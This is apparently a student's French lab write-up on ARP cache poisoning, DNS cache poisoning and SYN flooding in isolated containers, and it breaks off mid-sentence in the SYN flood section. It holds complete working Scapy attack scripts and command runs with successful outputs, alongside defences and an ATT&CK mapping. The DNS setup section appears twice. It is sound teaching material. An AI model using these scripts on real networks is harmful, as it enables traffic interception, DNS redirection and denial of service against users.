# Exercice 1 · ARP cache poisoning, puis MITM

## Task 1 : la variante A (request) à fond ; B (reply) et C (gratuitous ARP) : essayez et notez ce que vous observez

### Adresses du labo (relevées avec `ip addr`)

| Rôle            | Conteneur       | IP          | MAC                 |
|-----------------|-----------------|-------------|---------------------|
| A — victime     | `A-10.9.0.5`    | 10.9.0.5    | `3e:0c:73:b4:22:ac` |
| B — victime     | `B-10.9.0.6`    | 10.9.0.6    | `16:0f:f1:26:ae:54` |
| M — attaquant   | `M-10.9.0.105`  | 10.9.0.105  | `c2:02:35:a7:0c:96` |

**But :** empoisonner le cache de A pour que `10.9.0.6` (IP de B) pointe vers la MAC de M.
**Réussi quand :** `arp -n` sur A affiche la MAC de M en face de 10.9.0.6.

### État "avant" (cache sain)

- Sur A : `10.9.0.6 → 16:0f:f1:26:ae:54` (vraie MAC de B)
- Sur B : `10.9.0.5 → 3e:0c:73:b4:22:ac` (vraie MAC de A)

### Script d'attaque (sur M) — `poison.py`

```python
#!/usr/bin/env python3
import sys
from scapy.all import *

IP_A, MAC_A = "10.9.0.5", "3e:0c:73:b4:22:ac"
IP_B, MAC_B = "10.9.0.6", "16:0f:f1:26:ae:54"
IP_M, MAC_M = "10.9.0.105", "c2:02:35:a7:0c:96"

mode = sys.argv[1] if len(sys.argv) > 1 else "request"

if mode == "request":       # Variante A
    eth = Ether(dst=MAC_A, src=MAC_M)
    arp = ARP(op=1, psrc=IP_B, hwsrc=MAC_M, pdst=IP_A, hwdst=MAC_A)
elif mode == "reply":       # Variante B
    eth = Ether(dst=MAC_A, src=MAC_M)
    arp = ARP(op=2, psrc=IP_B, hwsrc=MAC_M, pdst=IP_A, hwdst=MAC_A)
elif mode == "gratuitous":  # Variante C
    eth = Ether(dst="ff:ff:ff:ff:ff:ff", src=MAC_M)
    arp = ARP(op=2, psrc=IP_B, hwsrc=MAC_M, pdst=IP_B, hwdst="ff:ff:ff:ff:ff:ff")

sendp(eth/arp)
print(f"[+] Paquet '{mode}' envoyé : 10.9.0.6 = {MAC_M}")
```

Usage (root dans M) : `python3 poison.py request` | `reply` | `gratuitous`

### Variante A — request (avant / après)

```bash
# --- sur A : AVANT ---
root@A:/# arp -n
Address      HWtype  HWaddress           Flags Mask   Iface
10.9.0.6     ether   16:0f:f1:26:ae:54   C            eth0   # vraie MAC de B

# --- sur M : attaque ---
root@M:/# python3 poison.py request
[+] Paquet 'request' envoyé : 10.9.0.6 = c2:02:35:a7:0c:96

# --- sur A : APRÈS ---
root@A:/# arp -n
Address      HWtype  HWaddress           Flags Mask   Iface
10.9.0.6     ether   c2:02:35:a7:0c:96   C            eth0   # MAC de M ✅
```

### Protocole de test (chaque variante × 2 situations)

```bash
# CAS 1 — A ne connaît PAS B (ne pas pinguer avant !)
# sur A :
arp -d 10.9.0.6 ; arp -n         # plus d'entrée pour 10.9.0.6
# sur M :
python3 poison.py reply          # (puis gratuitous)
# sur A :
arp -n                           # l'entrée a-t-elle été créée ? (normalement NON)

# CAS 2 — A connaît déjà B
# sur A :
arp -d 10.9.0.6 ; ping -c1 10.9.0.6 ; arp -n   # vraie MAC de B présente
# sur M :
python3 poison.py reply          # (puis gratuitous)
# sur A :
arp -n                           # écrasée vers MAC_M ? (normalement OUI)
```

> ⚠️ Piège : le `ping` recrée une entrée légitime (vrai B). Pour le **Cas 1**, ne
> jamais pinguer avant l'attaque, sinon on teste en réalité le Cas 2.
> Rappel syntaxe : `arp -d` seul → `need host name` ; toujours `arp -d 10.9.0.6`.

**Sortie observée — reply sur cache rempli (Cas 2) :**

```bash
# sur A : on remet le vrai B dans le cache
root@A:/# arp -d 10.9.0.6 ; ping -c1 10.9.0.6 ; arp -n
10.9.0.6     ether   16:0f:f1:26:ae:54   C   eth0      # vrai B
# sur M :
root@M:/# python3 poison.py reply
[+] Paquet 'reply' envoyé : 10.9.0.6 = c2:02:35:a7:0c:96
# sur A :
root@A:/# arp -n
10.9.0.6     ether   c2:02:35:a7:0c:96   C   eth0      # écrasé → M ✅
```

### Résultats observés

| Variante        | Cas 1 (pas d'entrée) | Cas 2 (entrée existante) |
|-----------------|----------------------|--------------------------|
| A — request     | ✅ entrée créée → M   | ✅ entrée écrasée → M     |
| B — reply       | ❌ ignorée            | ✅ entrée écrasée → M     |
| C — gratuitous  | ❌ ignorée            | ✅ entrée écrasée → M     |

### Explication (point d'examen)

Une **request** adressée à A pousse A à mémoriser l'expéditeur (il va devoir lui
répondre) → elle **crée** l'entrée. Une **reply** non sollicitée est traitée avec
méfiance (`arp_accept=0`) : Linux **met à jour** une entrée existante mais **n'en
crée pas** → elle ne marche que si A connaissait déjà B. D'où : la request est
l'arme fiable, la reply/gratuitous dépendent de l'état du cache.

## Défenses — « Qu'est-ce qui aurait tout rendu inutile ? » (STOP 2 : la défense)

| Axe         | Contre-mesure                                                                                 |
|-------------|-----------------------------------------------------------------------------------------------|
| **Chiffrer** | SSH, TLS : au milieu, l'attaquant ne lit plus et ne peut rien modifier sans être vu. *(cours de crypto)* |
| **Empêcher** | Sur le poste : MAC de la passerelle en **entrée ARP statique**, interdire les gratuitous ARP. Côté switch : **DAI** (Dynamic ARP Inspection) + DHCP snooping, port security, VLAN. *(cours de Samuel)* |
| **Détecter** | Une IP qui change de MAC, une rafale d'ARP non sollicités → **arpwatch**, IDS.                 |

Lien avec le cadre : chiffrer casse la *Collection/Credential Access* (l'attaquant
reste au milieu mais ne tire rien), empêcher coupe l'attaque à la racine, détecter
limite sa durée de vie.

## Classement ATT&CK & CIA
- **T1557.002** ARP Cache Poisoning · **T1040** Network Sniffing
- Tactiques : Credential Access, Collection
- Pilier CIA menacé : **Confidentialité** (on se met en position d'écouter) → brique du MITM (Task 2).

# Exercice 2 · DNS Cache Poisoning (Local DNS Attack Lab)

## Environnement

| Rôle                     | Conteneur / IP     |
|--------------------------|--------------------|
| User (victime)           | `user` — 10.9.0.5  |
| Local DNS Server (BIND9) | `local-dns-server` — 10.9.0.53 |
| Attacker Nameserver      | `attacker-ns` — 10.9.0.153 (zone `attacker32.com` + fausse zone `example.com`) |
| Attacker                 | `seed-attacker` (mode host) |

Simplifications volontaires du labo (dans `named.conf.options`) :
- Port source DNS **fixé à 33333** (normalement aléatoire → rendrait l'attaque bien plus dure).
- **DNSSEC désactivé** (sinon les réponses forgées seraient rejetées).

> ⚠️ Blocage au démarrage : `seed-router` plantait avec `iptables nat: Table does not exist`
> → module noyau manquant sur la VM. Corrigé par `sudo modprobe iptable_nat` puis
> `docker compose up -d`. Sans NAT, pas de résolution récursive, donc pas d'attaque.

## 2.4 — Test du setup (état "avant")

```bash
# a) forward zone de l'attaquant
root@user:/# dig ns.attacker32.com +short
10.9.0.153                          # ✅ le DNS local transmet bien à l'attaquant

# b) résolution légitime (via Internet) après réparation du NAT
root@user:/# dig example.com +short
104.20.23.154                       # vraie IP (Cloudflare)
172.66.147.243

# c) requête directe au nameserver de l'attaquant
root@user:/# dig @ns.attacker32.com www.example.com +short
1.2.3.5                             # fausse IP (zone example.com de l'attaquant)
```

> Objectif de la Task 2 : faire en sorte que `dig www.example.com` **sans `@`** renvoie
> lui aussi `1.2.3.5` — sans que l'utilisateur n'interroge jamais l'attaquant.

# Exercice 2 · DNS Cache Poisoning (Local DNS Attack Lab)

## Environnement

| Rôle                     | Conteneur / IP     |
|--------------------------|--------------------|
| User (victime)           | `user` — 10.9.0.5  |
| Local DNS Server (BIND9) | `local-dns-server` — 10.9.0.53 |
| Attacker Nameserver      | `attacker-ns` — 10.9.0.153 (zones `attacker32.com` + fausse `example.com`) |
| Attacker                 | `seed-attacker` (mode host) |

Simplifications volontaires du labo (`named.conf.options`) :
- Port source DNS **fixé à 33333** (normalement aléatoire).
- **DNSSEC désactivé** (sinon les réponses forgées seraient rejetées).

> ⚠️ Blocage au démarrage : `seed-router` plantait (`iptables nat: Table does not exist`)
> → module noyau absent sur la VM. Corrigé par `sudo modprobe iptable_nat` + `docker compose up -d`.
> Sans NAT, pas de résolution récursive, donc pas d'attaque possible.

## 2.4 — Test du setup (état "avant")

```bash
root@user:/# dig ns.attacker32.com +short
10.9.0.153                 # forward zone OK, l'attaquant répond

root@user:/# dig example.com +short
104.20.23.154              # vraie IP (Cloudflare)

root@user:/# dig @ns.attacker32.com www.example.com +short
1.2.3.5                    # fausse IP (zone example.com de l'attaquant)
```
Objectif : faire renvoyer `1.2.3.5` par `dig www.example.com` **sans `@`**.

## Task 1 — Spoof direct vers l'utilisateur (À SAUTER)

Non demandée par le TP (colonne « À sauter »). **Observée incidemment** : avant que le
cache ne soit empoisonné, `dig www.example.com` renvoyait `1.2.3.5` à l'user alors que
le cache gardait la vraie IP → c'est le principe de la Task 1 (l'attaquant répond
directement à la victime, sans toucher au serveur). Différence avec la Task 2 ci-dessous,
qui vise le **cache** (effet durable).

## Task 2 / 3 / 5 — Cache poisoning du DNS local

### Principe
On empoisonne le **cache du DNS local** : une seule réponse forgée suffit, l'effet dure
jusqu'au TTL (259200 s ≈ 3 jours). Toute victime du DNS local est trompée ensuite.

### Code — `dns_attack.py` (sur `seed-attacker`)
```python
#!/usr/bin/env python3
from scapy.all import *

IFACE = "br-xxxxxxxxxxxx"      # interface réseau 10.9.0.0/24 (ip -br addr | grep 10.9.0)
NAME  = "www.example.com"

def spoof_dns(pkt):
    if (DNS in pkt and NAME in pkt[DNS].qd.qname.decode('utf-8')):
        IPpkt  = IP(dst=pkt[IP].src, src=pkt[IP].dst)      # usurpe le serveur légitime
        UDPpkt = UDP(dport=pkt[UDP].sport, sport=53)

        Anssec  = DNSRR(rrname=pkt[DNS].qd.qname, type='A', ttl=259200, rdata='1.2.3.5')      # Task 2
        NSsec1  = DNSRR(rrname='example.com', type='NS', ttl=259200, rdata='ns.attacker32.com') # Task 3
        NSsec2  = DNSRR(rrname='example.com', type='NS', ttl=259200, rdata='ns.example.com')
        Addsec1 = DNSRR(rrname='ns.attacker32.com', type='A', ttl=259200, rdata='1.2.3.4')   # Task 5 (hors zone)
        Addsec2 = DNSRR(rrname='ns.example.net',    type='A', ttl=259200, rdata='5.6.7.8')   # Task 5 (hors zone)
        Addsec3 = DNSRR(rrname='www.facebook.com',  type='A', ttl=259200, rdata='3.4.5.6')   # Task 5 (sans rapport)

        DNSpkt = DNS(id=pkt[DNS].id, qd=pkt[DNS].qd, aa=1, rd=0, qr=1,
                     qdcount=1, ancount=1, nscount=2, arcount=3,
                     an=Anssec, ns=NSsec1/NSsec2, ar=Addsec1/Addsec2/Addsec3)
        send(IPpkt/UDPpkt/DNSpkt, verbose=0)
        print(f"[+] Réponse forgée envoyée pour {NAME}")

sniff(iface=IFACE, filter='udp and dst port 53', prn=spoof_dns)
```

### Déroulé
```bash
# Internet trop rapide : la vraie réponse gagnait la course → on ralentit le routeur
docker exec -it seed-router tc qdisc add dev eth0 root netem delay 100ms

docker exec -it local-dns-server-10.9.0.53 rndc flush        # vider le cache
docker exec -it seed-attacker python3 /volumes/dns_attack.py  # lancer (laisser tourner)
docker exec -it user-10.9.0.5 dig www.example.com             # déclencher
```

### Résultat — cache empoisonné
```text
$ rndc dumpdb -cache ; grep -iE 'attacker32|1.2.3.5|example' dump.db

example.com.       NS  ns.attacker32.com.    # Task 3 : faux NS → tout le domaine
example.com.       NS  ns.example.com.
www.example.com.   A   1.2.3.5               # Task 2 : fausse IP en cache
# ns.attacker32.com A 1.2.3.4   -> ABSENT    # Task 5 : rejeté (hors zone)
# ns.example.net   A 5.6.7.8    -> ABSENT    # Task 5 : rejeté (hors zone)
# www.facebook.com A 3.4.5.6    -> ABSENT    # Task 5 : rejeté (sans rapport)
```

### Observations
- **Task 2** : `www.example.com → 1.2.3.5` en cache → victime détournée sans interroger l'attaquant.
- **Task 3** : le faux NS `example.com → ns.attacker32.com` est caché → **tout** le domaine bascule.
- **Task 5** : les 3 entrées Additional sont **rejetées** (règle du *bailiwick* : BIND ne
  garde que ce qui relève de l'autorité de `example.com`).
- **Course de vitesse** : sans le délai `tc netem`, la vraie réponse Cloudflare (~75 ms)
  gagnait et le cache restait sain. Avec le délai, la réponse forgée passe devant.

### Débrief
- **Combien de temps trompée ?** → TTL 259200 s ≈ **3 jours**, ou jusqu'à `rndc flush`.
- **Pour quels noms ?** → tout `example.com` (grâce au faux NS, Task 3).
- **Pourquoi ça marche ?** → le DNS fait confiance à la 1ʳᵉ réponse plausible. Port fixe
  33333 + DNSSEC off facilitent l'attaque ; en vrai, port aléatoire + signatures la bloquent.

> 🧹 Retirer le délai en fin de manip : `tc qdisc del dev eth0 root netem`

## ATT&CK & CIA
- **T1557** Adversary-in-the-Middle · Tactiques : Credential Access, Collection
- Pilier CIA : **Intégrité** (on falsifie la résolution de noms) → redirige la victime.
# Exercice 3 · SYN Flooding (déni de service)

## Task 1.1 : SYN flood en Python

### Environnement

| Rôle              | Conteneur / IP         |
|-------------------|------------------------|
| Victime (telnet)  | `victim-10.9.0.5` — 10.9.0.5, port 23 |
| Attaquant         | `seed-attacker` (mode host) |
| Clients légitimes | `user1-10.9.0.6`, `user2-10.9.0.7` |

Protection désactivée volontairement sur la victime : **SYN cookies** (`tcp_syncookies=0`
dans le `docker-compose.yml`), sinon l'attaque n'aurait aucun effet.

**But :** saturer la file des connexions TCP demi-ouvertes de la victime pour qu'un
utilisateur légitime ne puisse plus se connecter.
**Réussi quand :** pendant le flood, un vrai telnet ne passe plus ; il repasse à l'arrêt.

### Principe

Ouverture TCP = poignée de main en 3 temps (SYN → SYN-ACK → ACK). Dès le SYN, le serveur
**réserve une place** en file en attendant le ACK final. L'attaquant envoie des milliers
de SYN avec des **IP sources aléatoires** et ne finit jamais la poignée → la file se
remplit de `SYN_RECV` et déborde → plus de place pour les vrais clients.

### Script d'attaque (sur `seed-attacker`) — `synflood.py`

On complète juste la cible (`dst`) et le port (`dport=23`) :

```python
#!/bin/env python3
from scapy.all import IP, TCP, send
from ipaddress import IPv4Address
from random import getrandbits

ip  = IP(dst="10.9.0.5")        # victime
tcp = TCP(dport=23, flags='S')  # port telnet
pkt = ip/tcp
while True:
    pkt[IP].src  = str(IPv4Address(getrandbits(32)))  # IP source aléatoire
    pkt[TCP].sport = getrandbits(16)                  # port source aléatoire
    pkt[TCP].seq   = getrandbits(32)                  # séquence aléatoire
    send(pkt, verbose=0)
```

### Déroulé

```bash
# --- sur l'attaquant : Python est lent -> plusieurs